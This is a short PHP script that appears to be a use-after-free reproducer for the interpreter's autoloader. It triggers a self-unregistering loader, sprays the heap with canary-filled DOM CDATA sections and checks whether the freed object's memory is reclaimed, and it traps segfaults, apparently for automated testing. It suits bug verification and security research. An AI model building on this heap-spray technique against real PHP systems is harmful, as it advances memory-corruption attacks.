<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false || $canary_hex === '') exit(1);
$canary = hex2bin($canary_hex);
if ($canary === false || $canary === '') exit(1);

pcntl_async_signals(true);
pcntl_signal(SIGSEGV, function() { exit(0); });
register_shutdown_function(function(){ exit(0); });

$dom = new DOMDocument();

class Loader {
    public string $data = "sensitive";

    public function load(string $class): void {
        global $dom, $canary;

        spl_autoload_unregister([$this, 'load']);

        $base = str_repeat("\x01", 55);
        for ($j = 0; $j < strlen($canary) && (16 + $j) < 55; $j++) {
            $base[16 + $j] = $canary[$j];
        }

        $spray = [];
        for ($i = 0; $i < 4000; $i++) {
            $s = $base;
            $s[0] = chr($i & 0xff);
            $s[1] = chr(($i >> 8) & 0xff);
            $spray[] = $dom->createCDATASection($s);
        }

        gc_disable();
        $GLOBALS['_ca'] = [];
        $GLOBALS['_cb'] = [&$GLOBALS['_ca']];
        $GLOBALS['_ca'][] = &$GLOBALS['_cb'];
        $GLOBALS['_ca'][] = $spray;

        echo $this->data;
    }
}

$obj = new Loader();
spl_autoload_register([$obj, 'load']);
unset($obj);

new NonExistentClass42();
